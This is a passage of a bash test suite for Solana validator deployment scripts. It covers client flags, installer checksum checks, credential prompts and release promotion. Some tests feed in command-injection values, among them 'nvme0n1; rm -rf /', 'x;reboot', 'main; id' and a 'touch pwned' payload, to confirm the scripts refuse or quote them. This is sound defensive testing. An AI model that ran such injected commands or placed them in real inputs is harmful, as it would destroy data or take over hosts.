  assert_contains "$(grep '^ARGS=' "$ne_dir/defaults")" 'ARGS="--web.listen-address=127.0.0.1:9100 '
  assert_contains "$(cat "$ne_dir/systemctl.calls")" "restart prometheus-node-exporter"

  it "node_exporter is told not to leave out /mnt, where the ledger and accounts are"
  assert_eq "$(grep '^ARGS=' "$ne_dir/defaults")" "$NE_WANT_ARGS"
  assert_not_contains "$(grep '^ARGS=' "$ne_dir/defaults")" "|mnt|"

  it "and perch gets a [[hosts]] entry for this machine, tied to its validator"
  assert_eq "$(sed -n '/^\[\[hosts\]\]/,$p' "$ne_dir/new.toml")" "$(printf '%s\n' '[[hosts]]' 'name = "val-1-hw"' 'url = "http://127.0.0.1:9100/metrics"' 'mountpoints = ["/", "/mnt/ledger"]' 'validator = "val-1"')"
  assert_contains "$ne_out" "disks read from node_exporter on 127.0.0.1:9100"

  it "the entry names the disks that are mounted, so one that goes missing is noticed"
  assert_contains "$(cat "$ne_dir/new.toml")" 'mountpoints = ["/", "/mnt/ledger"]'
  assert_not_contains "$(cat "$ne_dir/new.toml")" '/mnt/accounts'

  it "that entry is the one a later cutover adds Firedancer's metrics to"
  printf '%s\n' '[tiles.metric]' '    prometheus_listen_address = "10.1.2.3"' > "$ne_dir/fd.toml"
  printf '#!/bin/sh\ncase "$*" in *--version*) echo "perch 1.6.0 (abc)" ;; esac\n' > "$ne_dir/bin/perch"; chmod +x "$ne_dir/bin/perch"
  ( PATH="$ne_dir/bin:$PATH"; eval "$(perch_firedancer_on_cmd nobody-here "$ne_dir/fd.toml" | sed "1s|.*|perch_cfg=\"$ne_dir/new.toml\"|")" ) >/dev/null
  assert_eq "$(grep -A1 '^url = "http://127.0.0.1:9100/metrics"' "$ne_dir/new.toml" | tail -1)" 'firedancer_url = "http://10.1.2.3:7999/metrics"'

  ne_starter; rm -f "$ne_dir/apt.calls" "$ne_dir/systemctl.calls"
  ne_run >/dev/null
  it "node_exporter already there and already on loopback is not reinstalled or restarted"
  assert_file_missing "$ne_dir/apt.calls"
  assert_not_contains "$(cat "$ne_dir/systemctl.calls")" "restart"

  ne_starter; rm -f "$ne_dir/bin/prometheus-node-exporter"
  ne_out="$(APT_FAILS=1 ne_run)"
  it "node_exporter that cannot be installed costs the entry, not the install"
  assert_contains "$ne_out" "node_exporter could not be installed"
  assert_not_contains "$(cat "$ne_dir/new.toml")" "[[hosts]]"

  printf '%s\n' '[[hosts]]' 'name = "theirs"' 'url = "http://10.0.0.5:9100/metrics"' > "$ne_dir/new.toml"; rm -f "$ne_dir/apt.calls"
  ne_out="$(ne_run)"
  it "a starter config that already has a [[hosts]] entry is not given a second"
  assert_eq "$(grep -c '^\[\[hosts\]\]' "$ne_dir/new.toml")" "1"
  assert_file_missing "$ne_dir/apt.calls"

  ne_starter; printf '%s\n' '# defaults' 'ARGS="--web.listen-address=127.0.0.1:9100"' > "$ne_dir/defaults"; rm -f "$ne_dir/systemctl.calls"
  ne_run >/dev/null
  it "a node_exporter set up before, which still leaves out /mnt, is corrected and restarted"
  assert_eq "$(grep '^ARGS=' "$ne_dir/defaults")" "$NE_WANT_ARGS"
  assert_contains "$(cat "$ne_dir/systemctl.calls")" "restart prometheus-node-exporter"
  rm -rf "$ne_dir"

  # perch's installer runs as root: the lines that check it first, lifted from
  # the dry run and run against scratch files
  pi_dir="$(mktemp -d)"; mkdir "$pi_dir/bin"
  command -v sha256sum >/dev/null 2>&1 || { printf '#!/bin/sh\nexec shasum -a 256 "$@"\n' > "$pi_dir/bin/sha256sum"; chmod +x "$pi_dir/bin/sha256sum"; }
  pi_check="$(printf '%s\n' "$out" | sed -n '/^ *if ! (cd "\$WORK" && grep -E .*install/,/^ *fi$/p')"
  pi_run() { ( PATH="$pi_dir/bin:$PATH"; WORK="$pi_dir"; eval "$pi_check"; echo "ran the installer" ) 2>&1; }
  printf '#!/bin/sh\necho perch installer\n' > "$pi_dir/install.sh"
  pi_sum="$(PATH="$pi_dir/bin:$PATH" sha256sum "$pi_dir/install.sh" | cut -d' ' -f1)"

  it "the dry run checks perch's installer against the release checksums before running it"
  assert_order "$out" 'SHA256SUMS | sha256sum -c -' 'bash "$WORK/install.sh" --version'

  printf '%s  %s\n' "0000000000000000000000000000000000000000000000000000000000000000" "perch-x86_64-unknown-linux-musl.tar.gz" "$pi_sum" "install.sh" > "$pi_dir/SHA256SUMS"
  it "an installer that matches its published checksum is run"
  assert_eq "$(pi_run)" "ran the installer"

  echo "echo tampered" >> "$pi_dir/install.sh"
  it "an installer that does not match is not run"
  assert_contains "$(pi_run)" "does not match the checksum published with the release"
  assert_not_contains "$(pi_run)" "ran the installer"

  printf '%s  %s\n' "$pi_sum" "perch-x86_64-unknown-linux-musl.tar.gz" > "$pi_dir/SHA256SUMS"
  it "nor is one the checksum list does not mention at all"
  assert_not_contains "$(pi_run)" "ran the installer"
  rm -rf "$pi_dir"

  it "--no-perch skips it"
  assert_contains "$(arise "${cl_base[@]}" --no-xdp --no-perch)" "Skipping perch watchtower"

  out="$(arise "${cl_base[@]}" --no-xdp --client agave --client-version v4.4.1)"

  it "agave builds from the Anza repo"
  assert_contains "$out" "CLIENT_REPO=https://github.com/anza-xyz/agave.git"

  it "agave gets no Jito flags"
  assert_not_contains "$out" "--block-engine-url"

  it "agave gets no tip programs"
  assert_not_contains "$out" "--tip-payment-program-pubkey"

  out="$(arise "${cl_base[@]}" --client firedancer --fd-tag v1.2.3)"

  it "firedancer builds nothing from source"
  assert_contains "$out" "Firedancer ships as a binary"

  it "firedancer writes validator.sh with the Block Engine settings for reawaken to read"
  assert_contains "$out" "--block-engine-url https://frankfurt.mainnet.block-engine.jito.wtf"

  it "firedancer leaves sol.service disabled"
  assert_contains "$out" "IS_FIREDANCER=true"

  it "firedancer hands over to reawaken stage with the release and the admin user"
  assert_contains "$out" "reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --admin-user monarch --fd-tag v1.2.3 --generate-signer"

  it "firedancer passes a supplied arb signer on"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --fd-tag v1.2.3 --hexis-signer "$WORK/signer.json")" \
    "--hexis-signer $WORK/signer.json"

  it "firedancer points at cutover to start it"
  assert_contains "$out" "./system.sh firedancer --host 1.2.3.4"
  assert_not_contains "$out" "reawaken.sh cutover"

  it "--fd-vanilla hands a binary you built to reawaken stage, with no signer"
  out_up="$(arise "${cl_base[@]}" --client firedancer --fd-vanilla --fd-binary "$WORK/binary")"
  assert_contains "$out_up" "reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --admin-user monarch --fd-binary $WORK/binary --vanilla"
  assert_not_contains "$out_up" "--generate-signer"

  it "--client firedancer --bam hands the FireBAM binary and the region's BAM node to reawaken stage"
  out_up="$(arise "${cl_base[@]}" --client firedancer --bam --fd-binary "$WORK/binary" --jito-region frankfurt)"
  assert_contains "$out_up" "reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --admin-user monarch --fd-binary $WORK/binary --bam --bam-url http://fra.mainnet.bam.jito.wtf"
  assert_not_contains "$out_up" "--generate-signer"
  assert_contains "$out_up" "./system.sh firebam --host 1.2.3.4"
  it "--fd-build has the server build FireBAM at that tag, with no binary from you"
  out_up="$(arise "${cl_base[@]}" --client firedancer --bam --fd-build v26.12.0 --jito-region frankfurt)"
  assert_contains "$out_up" "reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --admin-user monarch --fd-build v26.12.0 --bam --bam-url http://fra.mainnet.bam.jito.wtf"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --fd-vanilla --fd-build v26.11.4)" "--fd-build v26.11.4 --vanilla"
  it "--fd-build takes a source tag, one way to get the binary, and only a Firedancer built from source"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --bam --fd-build 'v26.11.4+concorde.1')" "--fd-build takes a tag of the source repository"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --bam --fd-build 'main; id')" "--fd-build takes a tag of the source repository"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --bam --fd-build v26.12.0 --fd-binary "$WORK/binary")" "Pass either --fd-build or --fd-binary, not both"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --fd-build v26.12.0)" "--fd-build builds FireBAM (--bam) or vanilla Firedancer (--fd-vanilla) from source"
  assert_contains "$(arise "${cl_base[@]}" --client jito --fd-build v26.12.0)" "only go with --client firedancer"

  it "FireBAM is not held to mainnet, and takes no Yuca client, vanilla flag or arb signer"
  out_up="$(arise --host 1.2.3.4 --vote-account "$PK" --network testnet --dry-run --no-auto-disks \
    --ssh-key "$WORK/key" --identity "$WORK/id.json" --client firedancer --bam --fd-binary "$WORK/binary")"
  assert_not_contains "$out_up" "requires --network mainnet"
  assert_contains "$out_up" "--bam --bam-url http://"
  assert_contains "$out_up" "testnet.bam.jito.wtf"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --bam --fd-binary "$WORK/binary" --fd-vanilla)" "--bam does not go with --fd-vanilla"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --bam --fd-binary "$WORK/binary" --yuca --yuca-builders a.test:1)" "do not run together"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --bam --fd-binary "$WORK/binary" --hexis-signer "$WORK/signer.json")" "belong to the Hexis Concorde, not to FireBAM"

  it "--fd-vanilla is not held to mainnet"
  out_up="$(arise --host 1.2.3.4 --vote-account "$PK" --network testnet --dry-run --no-auto-disks \
    --ssh-key "$WORK/key" --identity "$WORK/id.json" --client firedancer --fd-vanilla --fd-binary "$WORK/binary")"
  assert_not_contains "$out_up" "requires --network mainnet"
  assert_contains "$out_up" "--fd-binary $WORK/binary --vanilla"

  it "--fd-vanilla needs the binary, and takes no Hexis release or signer"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --fd-vanilla)" "--fd-vanilla needs --fd-build <tag>, which builds it on the server, or --fd-binary <path>"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --fd-vanilla --fd-tag v1.2.3)" "Vanilla Firedancer has no prebuilt releases"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --fd-vanilla --fd-binary "$WORK/binary" --hexis-signer "$WORK/signer.json")" "belong to the Hexis Concorde"
  assert_contains "$(arise "${cl_base[@]}" --fd-vanilla)" "only go with --client firedancer"

  it "a FireYuca tag hands the builders to reawaken stage, with no signer"
  out_up="$(arise "${cl_base[@]}" --client firedancer --fd-tag 'v26.11.3+fireyuca.1' --yuca-builders a.test:18200,b.test:18200 --yuca-bundle-streams 2)"
  assert_contains "$out_up" "reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --admin-user monarch --fd-tag v26.11.3+fireyuca.1 --yuca --yuca-builders a.test:18200,b.test:18200 --yuca-bundle-streams 2"
  assert_not_contains "$out_up" "--generate-signer"

  it "--client firedancer --yuca without a tag leaves the newest release to reawaken"
  out_up="$(arise "${cl_base[@]}" --client firedancer --yuca --yuca-builders a.test:18200)"
  assert_contains "$out_up" "reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --admin-user monarch --yuca --yuca-builders a.test:18200"

  it "FireYuca is not held to mainnet, and needs its builders"
  out_up="$(arise --host 1.2.3.4 --vote-account "$PK" --network testnet --dry-run --no-auto-disks \
    --ssh-key "$WORK/key" --identity "$WORK/id.json" --client firedancer --yuca --yuca-builders a.test:18200)"
  assert_not_contains "$out_up" "requires --network mainnet"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --fd-tag 'v26.11.3+fireyuca.1')" "--yuca needs --yuca-builders"

  it "FireYuca takes no Hexis signer, no vanilla flag and no AgaveYuca release"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --yuca --yuca-builders a.test:1 --hexis-signer "$WORK/signer.json")" "not to FireYuca"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --yuca --yuca-builders a.test:1 --fd-vanilla --fd-binary "$WORK/binary")" "--yuca does not go with --fd-vanilla"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --yuca --yuca-builders a.test:1 --yuca-tag 'v4.5.0-jito+agaveyuca.1')" "are for AgaveYuca"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --yuca --yuca-builders a.test:1 --fd-tag 'v26.11.1+concorde.4')" "that is not a FireYuca release"

  it "--yuca with the jito client is AgaveYuca: its binary ahead on PATH and the client's flags in validator.sh"
  out_up="$(arise "${cl_base[@]}" --yuca --yuca-tag 'v4.5.0-jito+agaveyuca.1' --yuca-builders a.test:18200,b.test:18200 --yuca-bundle-streams 4)"
  assert_contains "$out_up" "PATH=/home/sol/yuca:/home/sol/.local/share/solana/install/releases/active_release/bin"
  assert_contains "$out_up" "    --yuca-builders a.test:18200,b.test:18200 \\"
  assert_contains "$out_up" "    --yuca-bundle-streams 4 \\"
  assert_contains "$out_up" "--block-engine-url"
  assert_contains "$out_up" "download agave-validator-linux-amd64 of v4.5.0-jito+agaveyuca.1 from yuca-gg/agaveyuca"
  assert_contains "$out_up" "BUILD_FROM_SOURCE=false"
  assert_contains "$out_up" "get-yuca-config"

  it "bundle streams are left to the build when not given"
  assert_not_contains "$(arise "${cl_base[@]}" --yuca --yuca-builders a.test:18200)" "--yuca-bundle-streams"

  it "AgaveYuca does not go with BAM, Hexis or plain Agave, and needs its builders"
  assert_contains "$(arise "${cl_base[@]}" --yuca --yuca-builders a.test:1 --bam)" "--yuca does not go with --bam"
  assert_contains "$(arise "${cl_base[@]}" --yuca --yuca-builders a.test:1 --hexis --hexis-binary "$WORK/binary")" "--yuca does not go with --hexis"
  assert_contains "$(arise "${cl_base[@]}" --client agave --yuca --yuca-builders a.test:1)" "--yuca needs --client jito"
  assert_contains "$(arise "${cl_base[@]}" --yuca)" "--yuca needs --yuca-builders"
  assert_contains "$(arise "${cl_base[@]}" --yuca-builders a.test:1)" "only go with --yuca"
  assert_contains "$(arise "${cl_base[@]}" --yuca --yuca-builders 'http://a.test:1')" "is not host:port"
  assert_contains "$(arise "${cl_base[@]}" --yuca --yuca-builders a.test:1 --yuca-tag 'v26.11.3+fireyuca.1')" "is not an AgaveYuca release"
  assert_contains "$(arise "${cl_base[@]}" --yuca --yuca-builders a.test:1 --yuca-tag v1 --yuca-binary "$WORK/binary")" "either --yuca-tag or --yuca-binary"

  it "builders left in the environment do not stop a run that does not use Yuca"
  assert_not_contains "$(YUCA_BUILDERS=a.test:1 arise "${cl_base[@]}")" "only go with --yuca"

  it "firedancer is mainnet only"
  assert_contains "$(arise --host 1.2.3.4 --vote-account "$PK" --network testnet --dry-run \
    --ssh-key "$WORK/key" --identity "$WORK/id.json" --client firedancer)" "requires --network mainnet"

  it "--hexis needs the jito client"
  assert_contains "$(arise "${cl_base[@]}" --client agave --hexis --hexis-binary "$WORK/binary")" "--hexis needs --client jito"

  it "an unknown client is refused"
  assert_contains "$(arise "${cl_base[@]}" --client frankendancer)" "--client must be"

  it "--fd-tag without the firedancer client is refused"
  assert_contains "$(arise "${cl_base[@]}" --fd-tag v1)" "only go with --client firedancer"

  it "a vote account that is not a pubkey is refused"
  assert_contains "$(arise --host 1.2.3.4 --vote-account 'x;reboot' --network mainnet --dry-run \
    --ssh-key "$WORK/key" --identity "$WORK/id.json")" "not a valid base58 pubkey"

  it "a disk that is not a /dev path is refused"
  assert_contains "$(arise "${cl_base[@]}" --ledger-disk 'nvme0n1; rm -rf /')" "must be a /dev path"

  # --- lib/remote.sh ---
  source "${ROOT}/lib/remote.sh"

  it "a wrapped script is parsed whole and reads no stdin"
  assert_eq "$(printf 'echo one\ncat\necho two\n' | wrap_script | bash)" "$(printf 'one\ntwo')"

  it "a wrapped script stops at the first failing command"
  assert_eq "$(printf 'echo one\nfalse\necho two\n' | wrap_script | bash; echo "rc=$?")" "$(printf 'one\nrc=1')"

  it "a wrapped script's exit status is the script's"
  printf 'exit 7\n' | wrap_script | bash; assert_eq "$?" "7"

  it "emit_vars quotes values so they cannot run as code"
  # shellcheck disable=SC2034  # read by name through emit_vars
  HOSTILE='x"; touch '"$WORK"'/pwned; echo "'
  ( emit_vars HOSTILE; echo 'printf "%s" "$HOSTILE" > /dev/null' ) | wrap_script | bash
  assert_file_missing "$WORK/pwned"

  it "the sudo password is sent on stdin, never on the command line"
  sudo_run() {   # <log name> <root_script | other shell text>; env comes from the caller
    bash -c "
      source '${ROOT}/lib/hexis.sh'; source '${ROOT}/lib/remote.sh'
      SSH_KEY='$WORK/key'; SSH_HOST=1.2.3.4; SOL_USER=sol; ADMIN_USER=monarch; DRY_RUN=false; remote_init
      $2" > "$WORK/$1.out" 2>&1
  }
  STUB_LOG="$WORK/ssh.log" SUDO_PASS='s3cret-pass' sudo_run pass "ask_sudo_pass && echo 'echo hi' | root_script"
  assert_not_contains "$(cat "$WORK/ssh.log")" "s3cret-pass"

  it "root scripts run through the admin user with sudo reading stdin"
  assert_contains "$(cat "$WORK/ssh.log")" "monarch@1.2.3.4 sudo -k -S -p '' bash -s"

  it "with passwordless sudo no password line is put in front of the script"
  STUB_SUDO_NOPASS=1 STUB_LOG="$WORK/nopass.ssh" STUB_SCRIPT_LOG="$WORK/nopass.scripts" SUDO_PASS='s3cret-pass' \
    sudo_run nopass "ask_sudo_pass && echo 'echo hi' | root_script"
  assert_contains "$(cat "$WORK/nopass.ssh")" "monarch@1.2.3.4 sudo -n bash -s"
  assert_not_contains "$(cat "$WORK/nopass.ssh")" "sudo -k -S"
  assert_not_contains "$(cat "$WORK/nopass.scripts")" "s3cret-pass"
  assert_contains "$(cat "$WORK/nopass.out")" "passwordless sudo"

  it "with passwordless sudo nobody is asked for a password"
  STUB_SUDO_NOPASS=1 STUB_LOG="$WORK/noprompt.ssh" sudo_run noprompt "ask_sudo_pass < /dev/null && echo SETTLED"
  assert_contains "$(cat "$WORK/noprompt.out")" "SETTLED"
  assert_not_contains "$(cat "$WORK/noprompt.out")" "Enter sudo password"

  it "a root script refuses to run before sudo has been checked"
  STUB_LOG="$WORK/unasked.ssh" SUDO_PASS='s3cret-pass' sudo_run unasked "echo 'echo hi' | root_script; echo status=\$?"
  assert_contains "$(cat "$WORK/unasked.out")" "status=1"
  assert_file_missing "$WORK/unasked.ssh"

  it "a connection that ends under a root script is told apart from the script failing"
  sudo_run dropped "admin_root_exec() { cat >/dev/null; return 255; }; echo 'echo hi' | root_script; echo status=\$?"
  assert_contains "$(cat "$WORK/dropped.out")" "The connection to monarch@1.2.3.4 ended before the steps running there reported back"
  assert_contains "$(cat "$WORK/dropped.out")" "./system.sh --host 1.2.3.4"
  assert_contains "$(cat "$WORK/dropped.out")" "status=255"

  it "and a script that fails keeps its own status, with nothing said about the connection"
  sudo_run failed "admin_root_exec() { cat >/dev/null; return 3; }; echo 'echo hi' | root_script; echo status=\$?"
  assert_contains "$(cat "$WORK/failed.out")" "status=3"
  assert_not_contains "$(cat "$WORK/failed.out")" "connection"
fi

# === Hexis credentials ======================================================
if should_run "credentials"; then
group "Hexis credentials (never in the repository)"
  F="$ROOT/test/fixtures"
  hexis_args=("${arise_base[@]}" --ssh-key "$WORK/key" --identity "$WORK/id.json"
              --hexis --hexis-binary "$WORK/binary" --hexis-signer "$WORK/signer.json")
  touch "$WORK/key" "$WORK/id.json" "$WORK/binary" "$WORK/signer.json"
  no_creds() { ( unset HEXIS_JUP_KEY SOLANA_METRICS_CONFIG_ARB; "$@" ); }

  it "no script carries a Jupiter key or a metrics token as a default"
  leaked="$(cd "$ROOT" && grep -lE 'HEXIS_JUP_KEY:-[^}]|SOLANA_METRICS_CONFIG_ARB:-[^}]|p=apiv[0-9]_[A-Za-z0-9]' ./*.sh lib/*.sh README.md || true)"
  assert_eq "$leaked" ""

  it "lib/hexis.sh has no default for either credential"
  assert_eq "$(no_creds bash -c "source '${ROOT}/lib/hexis.sh'; echo \"[\$HEXIS_JUP_KEY][\$HEXIS_METRICS_CONFIG]\"")" "[][]"

  out="$(STUB_RESPONSES=$F/host-fresh.responses no_creds arise "${hexis_args[@]}")"; rc=$?
  it "arise --hexis stops when the credentials were never given"
  assert_eq "$rc" "1"
  assert_contains "$out" "--hexis-jup-key"
  assert_contains "$out" "--hexis-metrics-config"

  it "it stops before anything is written for the host"
  assert_not_contains "$out" "arb-config.toml"

  out="$(STUB_RESPONSES=$F/host-fresh.responses no_creds arise "${hexis_args[@]}" \
        --hexis-jup-key flag-key --hexis-metrics-config 'host=https://flag,p=flag-pw')"
  it "the flags supply them"
  assert_contains "$out" 'jup_key        = "flag-key"'
  assert_contains "$out" 'export SOLANA_METRICS_CONFIG_ARB="host=https://flag,p=flag-pw"'

  printf '%s\n' '# from Hexis' 'HEXIS_JUP_KEY="file-key"' "SOLANA_METRICS_CONFIG_ARB='host=https://file,p=file-pw'" > "$WORK/hexis.env"
  out="$(STUB_RESPONSES=$F/host-fresh.responses HEXIS_ENV_FILE="$WORK/hexis.env" no_creds arise "${hexis_args[@]}")"
  it "hexis.env supplies them"
  assert_contains "$out" 'jup_key        = "file-key"'
  assert_contains "$out" 'export SOLANA_METRICS_CONFIG_ARB="host=https://file,p=file-pw"'

  printf '%s\n' 'HEXIS_JUP_KEY=x; touch '"$WORK"'/env-ran' > "$WORK/hostile.env"
  HEXIS_ENV_FILE="$WORK/hostile.env" no_creds bash -c "source '${ROOT}/lib/hexis.sh'" >/dev/null 2>&1
  it "hexis.env is read, not run"
  assert_file_missing "$WORK/env-ran"

  out="$(STUB_RESPONSES=$F/host-fresh.responses HEXIS_ENV_FILE="$WORK/hexis.env" arise "${hexis_args[@]}")"
  it "the environment wins over hexis.env"
  assert_contains "$out" 'jup_key        = "test-jup-key"'

  out="$(STUB_RESPONSES=$F/host-fresh.responses no_creds arise "${hexis_args[@]}" \
        --hexis-jup-key "" --hexis-metrics-config "")"; rc=$?
  it "an empty value is a decision to go without, and is said out loud"
  assert_eq "$rc" "0"
  assert_contains "$out" "No Jupiter API key"
  assert_contains "$out" "No arb metrics config"
  assert_not_contains "$out" "jup_key        ="

  out="$(no_creds ascend migrate --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --dry-run)"; rc=$?
  it "ascend migrate stops when the credentials were never given"
  assert_eq "$rc" "1"
  assert_contains "$out" "Hexis credentials are not kept in this repository"

  out="$(no_creds ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --dry-run)"
  it "ascend upgrade, which writes neither, does not ask for them"
  assert_not_contains "$out" "Hexis credentials are not kept"

  # At a terminal the missing ones are asked for. HEXIS_ASSUME_TTY stands in for
  # the terminal; the answers are: key, save?, metrics string, save?
  ask_env="$WORK/asked/hexis.env"; mkdir -p "$WORK/asked"
  asking() { ( unset HEXIS_JUP_KEY SOLANA_METRICS_CONFIG_ARB; HEXIS_ASSUME_TTY=1 HEXIS_ENV_FILE="$ask_env" "$@" ); }
  ask_metrics='host=https://asked,db=d,u=u,p=asked-pw'

  out="$(printf '%s\n' 'asked-key' 'y' "$ask_metrics" '' | STUB_RESPONSES=$F/host-fresh.responses asking arise "${hexis_args[@]}" 2>&1)"; rc=$?
  it "at a terminal arise asks for the missing credentials and uses the answers"
  assert_eq "$rc" "0"
  assert_contains "$out" 'jup_key        = "asked-key"'
  assert_contains "$out" "export SOLANA_METRICS_CONFIG_ARB=\"${ask_metrics}\""

  it "the answers are saved to hexis.env, readable only by the owner"
  assert_eq "$(cat "$ask_env")" "$(printf '%s\n' 'HEXIS_JUP_KEY="asked-key"' "SOLANA_METRICS_CONFIG_ARB=\"${ask_metrics}\"")"
  assert_eq "$(find "$ask_env" -perm 600 | wc -l | tr -d ' ')" "1"

  out="$(STUB_RESPONSES=$F/host-fresh.responses asking arise "${hexis_args[@]}" </dev/null 2>&1)"; rc=$?
  it "the next run reads the saved file and asks nothing"
  assert_eq "$rc" "0"
  assert_not_contains "$out" "Enter the"
  assert_contains "$out" 'jup_key        = "asked-key"'

  rm -f "$ask_env"
  out="$(printf '%s\n' 'once-key' 'n' "$ask_metrics" 'n' | STUB_RESPONSES=$F/host-fresh.responses asking arise "${hexis_args[@]}" 2>&1)"
  it "answering no to saving uses the value for this run only"
  assert_contains "$out" 'jup_key        = "once-key"'
  assert_file_missing "$ask_env"

  printf '%s\n' '# from Hexis' 'HEXIS_JUP_KEY="old-key"' > "$ask_env"; chmod 644 "$ask_env"
  out="$(printf '%s\n' "$ask_metrics" 'y' | STUB_RESPONSES=$F/host-fresh.responses asking arise "${hexis_args[@]}" 2>&1)"
  it "only the missing one is asked for, and the rest of hexis.env is kept"
  assert_not_contains "$out" "Enter the Jupiter API key"
  assert_eq "$(cat "$ask_env")" "$(printf '%s\n' '# from Hexis' 'HEXIS_JUP_KEY="old-key"' "SOLANA_METRICS_CONFIG_ARB=\"${ask_metrics}\"")"
  assert_eq "$(find "$ask_env" -perm 600 | wc -l | tr -d ' ')" "1"

  rm -f "$ask_env"
  out="$(printf '%s\n' '' 'y' 'not-a-metrics-string' "$ask_metrics" 'y' | STUB_RESPONSES=$F/host-fresh.responses asking arise "${hexis_args[@]}" 2>&1)"; rc=$?
  it "Enter alone goes without the key and that choice is saved"
  assert_eq "$rc" "0"
  assert_contains "$out" "No Jupiter API key"
  assert_contains "$(cat "$ask_env")" 'HEXIS_JUP_KEY=""'

  it "a metrics string in the wrong form is asked for again"
  assert_contains "$out" "does not look like the arb metrics string"
  assert_contains "$out" "export SOLANA_METRICS_CONFIG_ARB=\"${ask_metrics}\""

  it "what is typed is never printed back"
  out="$(printf '%s\n' 'secret-key-value' 'n' "$ask_metrics" 'n' | STUB_RESPONSES=$F/host-fresh.responses asking arise "${hexis_args[@]}" --dry-run 2>&1 | grep -v 'jup_key  \|SOLANA_METRICS_CONFIG_ARB' | grep -c 'secret-key-value\|asked-pw')"
  assert_eq "$out" "0"

  rm -f "$ask_env"
  out="$(printf '%s\n' 'k' 'y' | asking ascend migrate --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --dry-run --yes 2>&1)"; rc=$?
  it "--yes never asks: a missing credential still stops the run"
  assert_eq "$rc" "1"
  assert_contains "$out" "Hexis credentials are not kept in this repository"
  assert_file_missing "$ask_env"
fi

# === flash loans ============================================================
if should_run "flash"; then
group "flash loans"
  F="$ROOT/test/fixtures"

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise "${arise_base[@]}" \
        --ssh-key "$WORK/key" --identity "$WORK/id.json" \
        --hexis --hexis-binary "$WORK/binary" --hexis-signer "$WORK/signer.json")"

  it "arise writes [flash_loan] by default"
  assert_contains "$out" 'marginfi_account = "93rXRLxa3nJ6WkEbsxHCPS6doffoVf4yXb8hxWaphPsw"'

  it "arise does not warn about authority when a signer is supplied"
  assert_not_contains "$out" "Flash loans will fail"

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise "${arise_base[@]}" \
        --ssh-key "$WORK/key" --identity "$WORK/id.json" \
        --hexis --hexis-binary "$WORK/binary")"

  it "arise warns when the marginfi account is set but the signer was generated"
  assert_contains "$out" "Flash loans will fail unless that account's authority is this signer"

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise "${arise_base[@]}" \
        --ssh-key "$WORK/key" --identity "$WORK/id.json" \
        --hexis --hexis-binary "$WORK/binary" --hexis-signer "$WORK/signer.json" --no-hexis-flash-loans)"

  it "--no-hexis-flash-loans drops the table"
  assert_not_contains "$out" 'marginfi_account ='

  it "--no-hexis-flash-loans says so"
  assert_contains "$out" "Flash loans off"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend upgrade --host 1.2.3.4 \
        --ssh-key "$WORK/key" --hexis-binary "$WORK/binary")"

  it "ascend reports flash-loan state read from the host's config"
  assert_contains "$out" "Flash loans:   ON via marginfi account 93rXRLxa3nJ6WkEbsxHCPS6doffoVf4yXb8hxWaphPsw"

  it "ascend says nothing about package upgrades on a host that has the needrestart rule"
  assert_not_contains "$out" "Package upgrades can restart the validator"

  { echo '*needrestart.conf*|missing'; cat "$F/host-hexis.responses"; } > "$WORK/no-nr-rule.responses"
  out="$(STUB_RESPONSES=$WORK/no-nr-rule.responses ascend upgrade --host 1.2.3.4 \
        --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" 2>&1)"

  it "ascend warns when a package upgrade could restart the validator, and gives the rule"
  assert_contains "$out" "Package upgrades can restart the validator on sol@1.2.3.4: needrestart is installed and /etc/needrestart/conf.d/90-validator.conf is not there."
  assert_contains "$out" "echo '\$nrconf{override_rc}{qr(^(sol|firedancer)\\.service\$)} = 0;' > /etc/needrestart/conf.d/90-validator.conf"
fi

# === releases: staging and promotion =======================================
if should_run "release"; then
group "release staging and promotion"
  F="$ROOT/test/fixtures"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend upgrade --host 1.2.3.4 \
        --ssh-key "$WORK/key" --hexis-tag 'v4.2.2+concorde.1')"

  it "upgrade stages into a versioned release directory"
  assert_contains "$out" "Staging: v4.2.2+concorde.1"

  it "upgrade promotes by default"
  assert_contains "$out" "Promoted v4.2.2+concorde.1"

  it "upgrade issues exit via the release that is still running"
  assert_contains "$out" "/home/sol/hexis/releases/4.2.1/agave-validator --ledger /mnt/ledger exit"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend upgrade --host 1.2.3.4 \
        --ssh-key "$WORK/key" --hexis-tag 'v4.2.2+concorde.1' --stage-only)"

  it "--stage-only does not promote"
  assert_not_contains "$out" "Promoted"

  it "--stage-only says what stays active"
  assert_contains "$out" "still points at 4.2.1"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" --list)"

  it "promote --list marks the active release"
  assert_contains "$out" "* 4.2.1   (active)"

  it "promote --list shows staged releases"
  assert_contains "$out" "v4.2.2+concorde.1"

